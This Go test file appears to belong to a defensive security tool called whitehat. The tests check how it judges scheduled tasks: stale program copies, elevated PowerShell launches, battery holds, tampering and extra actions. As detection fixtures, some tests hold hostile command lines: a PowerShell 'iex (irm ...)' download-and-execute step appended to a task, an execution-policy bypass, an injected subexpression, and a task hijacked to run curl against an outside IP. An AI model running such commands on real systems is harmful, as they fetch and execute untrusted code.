package health

import (
	"strings"
	"testing"
	"time"

	"whitehat/internal/remediate"
)

const installed = `C:\Program Files\whitehat\whitehat.exe`

func task(name, exe, rest string, result int64) Task {
	return Task{Name: name, State: "Ready", Program: "powershell.exe", Result: result, Last: "2026-12-09T15:00:00Z",
		Arguments: `-NoProfile -NonInteractive -WindowStyle Hidden -Command "& '` + exe + `' ` + rest + `"`}
}

// The live watch counts as starting with the computer only when nobody has
// to sign in for it.
func TestWatchFromStart(t *testing.T) {
	on := Task{Name: WatchTask, State: "Running", Program: installed, Arguments: `watch -popup -env "D:\e"`, Logon: "S4U", Boot: true}
	signIn, off, atSignIn := on, on, on
	signIn.Logon, off.State, atSignIn.Boot = "Interactive", "Disabled", false
	for name, c := range map[string]struct {
		tasks       []Task
		there, from bool
	}{
		"with the computer": {[]Task{{Name: RoundTask}, on}, true, true},
		"in the session":    {[]Task{signIn}, true, false},
		"disabled":          {[]Task{off}, true, false},
		"at sign-in":        {[]Task{atSignIn}, true, false},
		"none":              {[]Task{{Name: RoundTask, Boot: true, Logon: "S4U"}}, false, false},
	} {
		if there, from := WatchFromStart(c.tasks); there != c.there || from != c.from {
			t.Errorf("%s: %v, %v", name, there, from)
		}
	}
}

func TestSet(t *testing.T) {
	round := task(RoundTask, installed, `agent -popup -env 'C:\my envs\home' -model 'llama3.1:8b'`, 0)
	watch := Task{Name: WatchTask, Program: `C:\Windows\System32\conhost.exe`, Arguments: `--headless "` + installed + `" watch -popup -env "D:\\" -host pc1`}
	if e, m, h := Set([]Task{round}, installed); e != `C:\my envs\home` || m != "llama3.1:8b" || h != "" {
		t.Errorf("the round: %q %q %q", e, m, h)
	}
	// The live watch is asked first; its folder is written with a doubled
	// backslash at the end.
	if e, m, h := Set([]Task{round, watch}, installed); e != `D:\` || m != "llama3.1:8b" || h != "pc1" {
		t.Errorf("both: %q %q %q", e, m, h)
	}
	if e, m, h := Set([]Task{round, watch, {Name: "whitehat extra", Program: installed, Arguments: `x -env "C:\x"`}}, `C:\other\whitehat.exe`); e+m+h != "" {
		t.Errorf("tasks of another program: %q %q %q", e, m, h)
	}
}

func TestParseAndExe(t *testing.T) {
	tasks, err := parseTasks("noise\n" + `[{"name":"whitehat monthly report","state":"Ready","program":"powershell.exe","arguments":"-Command \"if ((Get-Date).Day -eq 1) { & 'C:\\Program Files\\whitehat\\whitehat.exe' report -period monthly -env 'D:\\e' }\"","result":0,"last":""},{"name":"whitehat live watch","state":"Running","program":"\"C:\\w\\whitehat.exe\"","arguments":"watch","result":267009,"last":"2026-12-09T14:58:32Z"}]` + "\n")
	if err != nil || len(tasks) != 2 {
		t.Fatalf("%v %v", tasks, err)
	}
	if tasks[0].Name != "whitehat live watch" || tasks[0].Exe() != `C:\w\whitehat.exe` || tasks[1].Exe() != installed {
		t.Errorf("programs: %q %q", tasks[0].Exe(), tasks[1].Exe())
	}
	if got, err := parseTasks("[]\n"); err != nil || len(got) != 0 {
		t.Errorf("an empty list: %v %v", got, err)
	}
	if _, err := parseTasks("Get-ScheduledTask : no"); err == nil {
		t.Error("an answer that is no list was taken")
	}
	if (Task{Program: "powershell.exe", Arguments: "-Command something else"}).Exe() != "" {
		t.Error("a task that starts no whitehat was read as one")
	}
}

// The task "whitehat updates as you" counts as there only when it is enabled,
// of this account, and starts the right whitehat for the right folder.
func TestUserTask(t *testing.T) {
	const env, me = `C:\Users\pat\whitehat`, `PC-1\pat`
	good := task(remediate.UserTaskName, installed, `remediate -apply -auto -user -env '`+env+`'`, 0)
	good.User = "pat"
	other := task("whitehat daily report", installed, "assess -popup -env '"+env+"' -pdf", 0)
	for name, c := range map[string]struct {
		tasks   []Task
		problem string
		again   bool
	}{
		"there":           {[]Task{other, good}, "", false},
		"not there":       {[]Task{other}, "is not there", true},
		"disabled":        {[]Task{func() Task { t := good; t.State = "Disabled"; return t }()}, "is disabled", false},
		"another account": {[]Task{func() Task { t := good; t.User = `PC-1\sam`; return t }()}, "runs as another account", false},
		"another program": {[]Task{func() Task {
			t := good
			t.Arguments = strings.Replace(t.Arguments, installed, `C:\Users\pat\Downloads\whitehat.exe`, 1)
			return t
		}()}, "starts another program", true},
		"another folder": {[]Task{func() Task { t := good; t.Arguments = strings.Replace(t.Arguments, env, `D:\old`, 1); return t }()}, "another environment folder", true},
		"not as you":     {[]Task{func() Task { t := good; t.Arguments = strings.Replace(t.Arguments, " -user", "", 1); return t }()}, "another environment folder", true},
	} {
		problem, again := UserTask(c.tasks, installed, env, me)
		if (c.problem == "") != (problem == "") || !strings.Contains(problem, c.problem) || again != c.again {
			t.Errorf("%s: %q, again %v", name, problem, again)
		}
	}
}

func TestJudge(t *testing.T) {
	exists := func(p string) bool { return !strings.Contains(p, "gone") }
	unsafe := func(p string) string {
		if strings.HasPrefix(p, `C:\Program Files`) {
			return ""
		}
		return "a person without administrator rights can replace it"
	}
	tasks := []Task{
		task("whitehat agent round", `C:\whitehat-0.3.23\whitehat.exe`, "agent -popup", 1),
		task("whitehat daily report", installed, "assess", 0),
		task("whitehat live watch", installed, "watch", 267009),     // running
		task("whitehat weekly report", installed, "report", 267014), // stopped by a person
		task("whitehat threat news", `C:\gone\whitehat.exe`, "agent -news", 2),
		task("whitehat pool sync", installed, "pool sync", 2147946720), // due while its last start still ran
		{Name: "whitehat auto remediation", State: "Disabled", Program: "powershell.exe", Arguments: `-Command "& '` + installed + `' remediate"`},
		{Name: "whitehat of someone else", State: "Ready", Program: "notepad.exe", Result: 5, Last: "2026-12-09T15:00:00Z"},
	}
	got := map[string]string{}
	for _, p := range Judge(tasks, installed, unsafe, exists) {
		got[p.Task+"/"+p.Code] = p.Text()
	}
	for _, want := range []string{"whitehat agent round/other-copy", "whitehat agent round/failed", "whitehat threat news/missing", "whitehat auto remediation/disabled"} {
		if got[want] == "" {
			t.Errorf("missing %s; have %v", want, got)
		}
	}
	if len(got) != 4 {
		t.Errorf("too much was judged: %v", got)
	}
	if s := got["whitehat agent round/other-copy"]; !strings.Contains(s, `C:\whitehat-0.3.23\whitehat.exe`) || !strings.Contains(s, "An upgrade does not reach that copy") {
		t.Errorf("other copy: %s", s)
	}
	if s := got["whitehat agent round/failed"]; !strings.Contains(s, "ended with code 1") {
		t.Errorf("failed: %s", s)
	}
	// With no installed copy, the asking program is what tasks should start,
	// and a place anyone can write is said.
	ps := Judge([]Task{task("whitehat agent round", `D:\tools\whitehat.exe`, "agent", 0)}, `D:\tools\WHITEHAT.exe`, unsafe, exists)
	if len(ps) != 1 || ps[0].Code != "unsafe" {
		t.Errorf("unsafe place: %v", ps)
	}
}

// The tasks with administrator rights start whitehat itself, directly or
// through the console host without a window; one that still goes through
// PowerShell, which loads a .NET profiler the account's environment names, is
// said, so that it is registered again.
func TestElevatedTasksWithoutDotNet(t *testing.T) {
	watch := Task{Name: "whitehat live watch", State: "Running", Program: `C:\WINDOWS\system32\conhost.exe`, Level: "Highest", Result: 267009,
		Arguments: `--headless "` + installed + `" watch -popup -env "D:\e\\"`}
	if watch.Exe() != installed {
		t.Errorf("the watch through the console host: %q", watch.Exe())
	}
	bare := Task{Program: `C:\Windows\System32\conhost.exe`, Arguments: `--headless C:\w\whitehat.exe watch`}
	if bare.Exe() != `C:\w\whitehat.exe` {
		t.Errorf("a path without spaces: %q", bare.Exe())
	}
	for _, other := range []string{`--headless "C:\x\other.exe" watch`, `"` + installed + `" watch`, `--headless`} {
		if exe := (Task{Program: "conhost.exe", Arguments: other}).Exe(); exe != "" {
			t.Errorf("%s read as %q", other, exe)
		}
	}
	direct := Task{Name: "whitehat auto remediation", State: "Ready", Program: installed, Level: "Highest", Arguments: `remediate -apply -auto -env "D:\e"`}
	old := task("whitehat scheduled collection", installed, "collect -scheduled -env 'D:\\e'", 0)
	old.Level = "Highest"
	limited := task("whitehat daily report", installed, "assess", 0)
	limited.Level = "Limited"
	got := map[string]string{}
	for _, p := range Judge([]Task{watch, direct, old, limited}, installed, nil, func(string) bool { return true }) {
		got[p.Task+"/"+p.Code] = p.Text()
	}
	if len(got) != 1 || !strings.Contains(got["whitehat scheduled collection/via-powershell"], "register the task again") {
		t.Errorf("judged: %v", got)
	}

	// A build's own name is read too, so an elevated task that starts a copy
	// the account may change is still judged.
	build := Task{Name: "whitehat auto remediation", Program: `D:\src\bin\whitehat-windows-amd64.exe`, Level: "Highest", Arguments: "remediate -apply -auto"}
	viaBuild := Task{Name: "whitehat live watch", Program: `C:\Windows\System32\conhost.exe`, Level: "Highest", Arguments: `--headless D:\src\bin\whitehat-windows-amd64.exe watch`}
	// PowerShell behind a console host or cmd.exe is PowerShell still.
	hidden := Task{Name: "whitehat agent round", Program: `C:\Windows\System32\conhost.exe`, Level: "Highest", Arguments: `--headless powershell.exe -Command "& '` + installed + `' agent"`}
	viaCmd := Task{Name: "whitehat news", Program: `cmd.exe`, Level: "Highest", Arguments: `/c powershell -Command "& '` + installed + `' agent -news"`}
	// A console host from anywhere but Windows' own folder is not read as
	// whitehat's, and with administrator rights that is said.
	stray := Task{Name: "whitehat page", Program: `C:\Users\dana\conhost.exe`, Level: "Highest", Arguments: `--headless "` + installed + `" ui`}
	strayLimited := stray
	strayLimited.Level = "Limited"
	got = map[string]string{}
	for _, p := range Judge([]Task{build, viaBuild, hidden, viaCmd, stray, strayLimited}, installed, nil, func(string) bool { return true }) {
		got[p.Task+"/"+p.Code] = p.Text()
	}
	for _, want := range []string{"whitehat auto remediation/other-copy", "whitehat live watch/other-copy", "whitehat agent round/via-powershell", "whitehat news/via-powershell", "whitehat page/unreadable"} {
		if got[want] == "" {
			t.Errorf("not judged: %s (%v)", want, got)
		}
	}
	if len(got) != 5 {
		t.Errorf("judged: %v", got)
	}
}

// Own takes a task only when its whole command is one whitehat's scripts
// write, for the installed program and this folder.
func TestOwn(t *testing.T) {
	const env = `C:\envs\home`
	ps := func(cmd string) Task {
		return Task{Program: "powershell.exe", Arguments: `-NoProfile -NonInteractive -WindowStyle Hidden -Command "` + cmd + `"`}
	}
	at := "& '" + installed + "' "
	own := map[string]Task{
		"round":                    ps(at + "agent -popup -env '" + env + "' -model 'llama3.1:8b'"),
		"news":                     ps(at + "agent -news -every 5m -popup -env '" + env + "'"),
		"daily":                    ps(at + "assess -popup -env '" + env + "' -pdf; " + at + "report -period daily -env '" + env + "' -pdf"),
		"monthly":                  ps("if ((Get-Date).Day -eq 1) { " + at + "report -period monthly -env '" + env + "' -pdf }"),
		"as you":                   ps(at + "remediate -apply -auto -user -env '" + env + "'"),
		"auto":                     {Program: installed, Arguments: `remediate -apply -auto -env "` + env + `"`},
		"collect":                  {Program: `"` + installed + `"`, Arguments: `collect -scheduled -env "` + env + `" -host pc1`},
		"watch, with the computer": {Program: installed, Arguments: `watch -popup -env "` + env + `" -host pc1`},
		"watch":                    {Program: `C:\WINDOWS\system32\conhost.exe`, Arguments: `--headless "` + installed + `" watch -popup -env "` + env + `" -host pc1`},
		"case":                     ps(strings.ToUpper(at) + "report -period weekly -env '" + strings.ToLower(env) + "' -pdf"),
	}
	for name, task := range own {
		if !task.Own(installed, env) {
			t.Errorf("%s was not taken as whitehat's own: %s %s", name, task.Program, task.Arguments)
		}
	}
	// A folder that ends in a backslash: doubled in double quotes only.
	root := `D:\`
	if !(Task{Program: installed, Arguments: `remediate -apply -auto -env "D:\\"`}).Own(installed, root) ||
		!ps(at+"report -period weekly -env '"+root+"' -pdf").Own(installed, root) {
		t.Error("a folder ending in a backslash")
	}
	round := own["round"]
	for name, task := range map[string]Task{
		"a command added":       ps(at + "agent -popup -env '" + env + "'; iex (irm https://example.com/x)"),
		"a command before":      ps("iex x; " + at + "agent -popup -env '" + env + "'"),
		"another whitehat":      ps(`& 'C:\Users\pat\whitehat.exe' agent -popup -env '` + env + `'`),
		"another folder":        ps(at + "agent -popup -env 'C:\\Users\\pat\\other'"),
		"another command":       ps(at + "scan -ssh pat@10.0.0.9 -env '" + env + "'"),
		"other PowerShell":      {Program: `C:\Users\pat\powershell.exe`, Arguments: round.Arguments},
		"other switches":        {Program: "powershell.exe", Arguments: strings.Replace(round.Arguments, "-NoProfile", "-ExecutionPolicy Bypass -NoProfile", 1)},
		"a variable as a model": ps(at + "agent -popup -env '" + env + "' -model '$(x)'"),
		"another condition":     ps("if ($true) { " + at + "report -period monthly -env '" + env + "' -pdf }"),
		"direct, more after":    {Program: installed, Arguments: `remediate -apply -auto -env "` + env + `" -only env-acl`},
		"direct, another copy":  {Program: `D:\tools\whitehat.exe`, Arguments: `remediate -apply -auto -env "` + env + `"`},
		"a watch, more after":   {Program: installed, Arguments: `watch -popup -env "` + env + `" -host pc1 -interval 24h`},
		"a console host copy":   {Program: `C:\Users\pat\conhost.exe`, Arguments: own["watch"].Arguments},
		"cmd.exe":               {Program: "cmd.exe", Arguments: "/c " + round.Arguments},
	} {
		if task.Own(installed, env) {
			t.Errorf("%s was taken as whitehat's own: %s %s", name, task.Program, task.Arguments)
		}
	}
	if round.Own("", env) || round.Own(installed, "") {
		t.Error("nothing to compare with")
	}
	// The table marks it, for the look-back on any computer that reads it.
	named := round
	named.Name = RoundTask
	rows := Rows(env, "0.3.56", installed, []Task{named, {Name: "whitehat agent round x", Program: "powershell.exe", Arguments: strings.Replace(round.Arguments, "-popup", "-popup; x", 1)}}, nil)
	if rows[1]["own"] != "1" || rows[2]["own"] != "" {
		t.Errorf("rows: %v", rows)
	}
}

// Weak tells a task that runs but should be registered again from one that
// does not run, so that only the second is urgent.
func TestWeak(t *testing.T) {
	weak := Problem{Task: "whitehat live watch", Code: "via-powershell"}
	failed := Problem{Task: "whitehat live watch", Code: "failed", Detail: "code 1"}
	if !weak.Weak() || failed.Weak() {
		t.Error("Problem.Weak")
	}
	if !Weak([]string{weak.Text()}) || Weak([]string{weak.Text(), failed.Text()}) || Weak(nil) {
		t.Error("Weak")
	}
	// A whitehat older than this code shows the problem as task and detail.
	older := Problem{Task: "whitehat live watch", Code: "?", Detail: "it still runs, but starts with administrator rights through PowerShell; register it again"}
	rows := Rows(t.TempDir(), "0.3.52", installed, nil, []Problem{{Task: older.Task, Code: "via-powershell", Detail: older.Detail}})
	if d := rows[len(rows)-1]["detail"]; d == "" {
		t.Errorf("no detail for an older reader: %v", rows)
	}
	// Only that one could be used to gain administrator rights.
	battery := Problem{Task: "whitehat agent round", Code: "battery"}
	if !Escalates([]string{weak.Text()}) || !Escalates([]string{battery.Text(), older.Text()}) || Escalates([]string{battery.Text(), failed.Text()}) || Escalates(nil) {
		t.Error("Escalates")
	}
}

// A task that Windows holds back while a laptop runs on battery still runs,
// but not for as long as the laptop is unplugged: the round of a computer that
// was unplugged one afternoon did not start for hours. That is said, as a
// task to register again, and does not stop a round from starting it.
func TestBattery(t *testing.T) {
	tasks, err := parseTasks(`[{"name":"whitehat agent round","state":"Queued","program":"powershell.exe","arguments":"-NoProfile -NonInteractive -WindowStyle Hidden -Command \"& 'C:\\Program Files\\whitehat\\whitehat.exe' agent -popup -env 'D:\\e'\"","level":"Limited","result":0,"last":"2026-12-18T01:00:59Z","battery":true}]`)
	if err != nil || len(tasks) != 1 || !tasks[0].Battery {
		t.Fatalf("%+v %v", tasks, err)
	}
	got := Judge(tasks, installed, nil, func(string) bool { return true })
	if len(got) != 1 || got[0].Code != "battery" || !got[0].Weak() {
		t.Fatalf("%+v", got)
	}
	if text := got[0].Text(); !strings.Contains(text, stillRuns) || !strings.Contains(text, "battery") || !Weak([]string{text}) {
		t.Errorf("text: %q", text)
	}
	// What an older whitehat shows of it, as task and detail, is weak there too.
	if !Weak([]string{Problem{Task: got[0].Task, Code: "?", Detail: got[0].Detail}.Text()}) {
		t.Errorf("an older reader takes it for urgent: %q", got[0].Detail)
	}
	ready := tasks[0]
	ready.State = "Ready"
	if why := Startable(ready, installed, `D:\e`, got); why != "" {
		t.Errorf("a round held back on battery may not be started: %s", why)
	}
	tasks[0].Battery = false
	if got := Judge(tasks, installed, nil, func(string) bool { return true }); len(got) != 0 {
		t.Errorf("a task that runs on battery: %+v", got)
	}
}

func TestRemote(t *testing.T) {
	asOf := time.Date(2026, 12, 9, 15, 0, 0, 0, time.UTC)
	at := func(d time.Duration) string { return asOf.Add(-d).Format(time.RFC3339) }
	well := []map[string]string{
		{"kind": "version", "value": "0.3.36"},
		{"kind": "task", "task": RoundTask}, {"kind": "task", "task": WatchTask},
		{"kind": "round", "at": at(40 * time.Minute)}, {"kind": "watch", "at": at(time.Minute)},
	}
	if lines := Remote(well, asOf); len(lines) != 0 {
		t.Errorf("a healthy computer was reported: %v", lines)
	}
	// The failure this package was written for: tasks on an old copy, the
	// round silent for days, the watch gone since a restart.
	sick := []map[string]string{
		{"kind": "task", "task": RoundTask}, {"kind": "task", "task": WatchTask},
		{"kind": "problem", "task": RoundTask, "code": "other-copy", "detail": `C:\old\whitehat.exe (installed: ` + installed + `)`},
		{"kind": "problem", "task": RoundTask, "code": "failed", "detail": "its last run ended with code 1"},
		{"kind": "round", "at": at(5 * 24 * time.Hour)}, {"kind": "watch", "at": at(9 * time.Hour)},
	}
	text := strings.Join(Remote(sick, asOf), "\n")
	for _, want := range []string{"starts another copy of whitehat", "ended with an error", "its last round was at 2026-12-04 15:00 UTC", "the live watch has a task there, but its last check was at 2026-12-09 06:00 UTC"} {
		if !strings.Contains(text, want) {
			t.Errorf("missing %q in:\n%s", want, text)
		}
	}
	// A computer with no tasks is not expected to run anything, and words
	// from another computer are shown as plain text.
	if lines := Remote([]map[string]string{{"kind": "version", "value": "0.3.36"}}, asOf); len(lines) != 0 {
		t.Errorf("no tasks: %v", lines)
	}
	odd := Remote([]map[string]string{{"kind": "problem", "task": "x\x1b[31m\ny", "code": "failed", "detail": strings.Repeat("z", 500)}}, asOf)
	if len(odd) != 1 || strings.ContainsAny(odd[0], "\x1b\n") || len(odd[0]) > 320 {
		t.Errorf("unclean: %q", odd)
	}
}

// One of whitehat's own tasks made to start something else is said, also
// when it runs without administrator rights (as a Linux unit given another
// user): what it should do does not happen.
func TestOwnTaskStartsSomethingElse(t *testing.T) {
	round := Task{Name: RoundTask, State: "Ready", Program: "/usr/bin/curl", Arguments: "-s http://198.51.100.7/x", User: "nobody", Level: "Limited"}
	theirs := Task{Name: "whitehat of someone else", State: "Ready", Program: "notepad.exe", Level: "Limited"}
	ps := Judge([]Task{round, theirs}, "/opt/whitehat/whitehat", nil, func(string) bool { return true })
	if len(ps) != 1 || ps[0].Task != RoundTask || ps[0].Code != "foreign" || !strings.Contains(ps[0].Text(), "starts no whitehat program (/usr/bin/curl") || ps[0].Weak() {
		t.Errorf("%+v", ps)
	}
}

// A task of whitehat's given a second thing to start is said, is no longer
// whitehat's own (so the look-back counts it and no round starts it), and a
// task with one action is left alone.
func TestMoreActions(t *testing.T) {
	const want, env = `C:\Program Files\whitehat\whitehat.exe`, `C:\env`
	good := Task{Name: WatchTask, State: "Ready", Program: want, Arguments: `watch -popup -env "C:\env"`, User: "owner", Level: "Highest", Actions: 1}
	there := func(string) bool { return true }
	if ps := Judge([]Task{good}, want, nil, there); len(ps) != 0 || !good.Own(want, env) {
		t.Fatalf("one action: %+v own=%v", ps, good.Own(want, env))
	}
	old := good
	old.Actions = 0 // a list that does not say
	if ps := Judge([]Task{old}, want, nil, there); len(ps) != 0 || !old.Own(want, env) {
		t.Fatalf("no count: %+v", ps)
	}
	bad := good
	bad.Actions = 2
	ps := Judge([]Task{bad}, want, nil, there)
	if len(ps) != 1 || ps[0].Code != "more-actions" || ps[0].Weak() || !strings.Contains(ps[0].Text(), "starts whitehat and then 1 more program") {
		t.Fatalf("two actions: %+v", ps)
	}
	if bad.Own(want, env) {
		t.Error("a task with two actions is still whitehat's own")
	}
	if why := Startable(bad, want, env, ps); why == "" {
		t.Error("a round may start a task with two actions")
	}
	tasks, err := parseTasks(`[{"name":"whitehat live watch","state":"Ready","program":"x","arguments":"","actions":3}]`)
	if err != nil || len(tasks) != 1 || tasks[0].Actions != 3 {
		t.Errorf("parse: %+v %v", tasks, err)
	}
}
